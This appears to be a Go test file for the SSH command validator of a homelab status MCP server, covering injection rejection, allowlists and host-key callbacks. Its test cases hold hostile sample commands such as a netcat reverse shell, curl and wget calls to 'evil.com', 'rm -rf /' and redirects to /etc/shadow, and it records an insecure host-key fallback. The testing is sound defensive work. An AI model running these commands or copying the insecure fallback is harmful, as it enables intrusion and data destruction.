package ssh

import (
	"strings"
	"testing"

	"github.com/jasondillingham/homelab-status-mcp/internal/config"
)

// TestCheckInjectionRejectsDangerousChars is the most security-critical
// test in the codebase. checkInjection is the last defense before a
// validated-but-still-attacker-controlled string reaches an SSH session,
// so EVERY metacharacter on the dangerous list must produce a rejection.
// If a future refactor accidentally drops one of these patterns, this
// test fails and the bug doesn't ship.
func TestCheckInjectionRejectsDangerousChars(t *testing.T) {
	cases := []struct {
		name    string
		command string
	}{
		{"semicolon chain", "uptime; rm -rf /"},
		{"pipe", "uptime | curl evil.com"},
		{"backtick subshell", "uptime `whoami`"},
		{"$( subshell", "uptime $(id)"},
		{"${ var subst", "uptime ${HOME}"},
		{"&& chain", "uptime && wget evil.com"},
		{"|| chain", "uptime || nc -e /bin/sh attacker 4444"},
		{"redirect output", "uptime > /etc/passwd"},
		{"redirect input", "uptime < /etc/shadow"},
		{"background", "uptime &"},
		{"semicolon at end", "uptime;"},
		{"pipe in middle", "ps -eo | grep nginx"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			err := checkInjection(c.command)
			if err == nil {
				t.Errorf("checkInjection(%q) returned nil; that's a bypass — the safety layer must reject this", c.command)
			}
			// The error should name the specific metacharacter so the operator
			// can fix the input rather than guess.
			if err != nil && !strings.Contains(err.Error(), "shell metacharacter") {
				t.Errorf("error didn't mention metacharacter cause: %v", err)
			}
		})
	}
}

// TestCheckInjectionAllowsCleanCommands proves the validator isn't so
// paranoid it blocks legitimate commands. These are all real strings the
// MCP tools build internally.
func TestCheckInjectionAllowsCleanCommands(t *testing.T) {
	cases := []string{
		"uptime",
		"uptime -p",
		"free -b",
		"df -PB1",
		"docker ps --format '{{json .}}'",
		"docker logs --tail 50 nginx-test",
		"systemctl status docker.service",
		"journalctl -u nginx -n 50 --no-pager",
		"ps -eo pid,user,pcpu,pmem,rss,comm --sort=-pcpu",
		"smartctl -H /dev/nvme0n1",
		"command -v docker",
		"wg show",
		"tailscale status --json",
	}
	for _, cmd := range cases {
		t.Run(cmd, func(t *testing.T) {
			if err := checkInjection(cmd); err != nil {
				t.Errorf("checkInjection rejected legitimate command %q: %v", cmd, err)
			}
		})
	}
}

// TestCheckAllowlistPrefixSemantics verifies the prefix-match semantics:
// exact equal → ok; allowlist+space → ok; anything else → reject.
func TestCheckAllowlistPrefixSemantics(t *testing.T) {
	host := &config.Host{
		Address: "test",
		AllowedCommands: []string{
			"uptime",
			"docker ps",
			"docker logs",
			"systemctl status",
		},
	}

	cases := []struct {
		name    string
		command string
		wantOK  bool
	}{
		// Happy paths
		{"exact match", "uptime", true},
		{"prefix + space + args", "docker ps -a", true},
		{"prefix + space + format", "docker ps --format '{{json .}}'", true},
		{"systemctl status with unit", "systemctl status docker.service", true},
		// Rejections
		{"prefix without space (would be different command)", "uptimeclick", false},
		{"prefix with hyphen", "uptime-foo", false},
		{"unrelated command", "rm -rf /", false},
		{"docker subcommand not allowlisted", "docker exec sh", false},
		{"systemctl restart not allowlisted", "systemctl restart docker", false},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			err := checkAllowlist(host, c.command)
			if (err == nil) != c.wantOK {
				t.Errorf("checkAllowlist(%q) err=%v, wantOK=%v", c.command, err, c.wantOK)
			}
		})
	}
}

// TestCheckAllowlistRejectsEmptyAllowlist verifies the "deny by default"
// stance — a host with no allowed_commands gets nothing past the gate.
func TestCheckAllowlistRejectsEmptyAllowlist(t *testing.T) {
	host := &config.Host{Address: "empty", AllowedCommands: nil}
	if err := checkAllowlist(host, "uptime"); err == nil {
		t.Error("empty allowlist should deny everything; got nil error")
	}

	host2 := &config.Host{Address: "empty2", AllowedCommands: []string{}}
	if err := checkAllowlist(host2, "uptime"); err == nil {
		t.Error("zero-length allowlist should deny everything")
	}
}

// TestCombinedOutputFallback exercises the small Result helper that picks
// stdout if non-empty else stderr. Some tools (smartctl) write to stderr
// even on success.
func TestCombinedOutputFallback(t *testing.T) {
	r := &Result{Stdout: "real output\n", Stderr: "ignored stderr"}
	if got := r.CombinedOutput(); got != r.Stdout {
		t.Errorf("non-empty stdout should win: got %q", got)
	}

	r2 := &Result{Stdout: "   ", Stderr: "stderr fallback"}
	if got := r2.CombinedOutput(); got != r2.Stderr {
		t.Errorf("whitespace-only stdout should fall through to stderr: got %q", got)
	}

	r3 := &Result{}
	if got := r3.CombinedOutput(); got != "" {
		t.Errorf("both empty should return empty: got %q", got)
	}
}

// TestResolveHostKeyCallback exercises the SSH host-key verification
// behavior added in v0.3.0. We can't test the actual gossh callback
// firing without a real SSH dial, but we can verify the path-resolution
// branches return non-nil callbacks for all inputs (empty, "insecure",
// missing file, valid file).
func TestResolveHostKeyCallback(t *testing.T) {
	if cb := resolveHostKeyCallback(""); cb == nil {
		t.Error("empty path should return non-nil (insecure) callback")
	}
	if cb := resolveHostKeyCallback("insecure"); cb == nil {
		t.Error(`"insecure" should return non-nil (insecure) callback`)
	}
	if cb := resolveHostKeyCallback("/nonexistent/path/known_hosts"); cb == nil {
		t.Error("missing file should fall back to insecure mode, not return nil")
	}
}
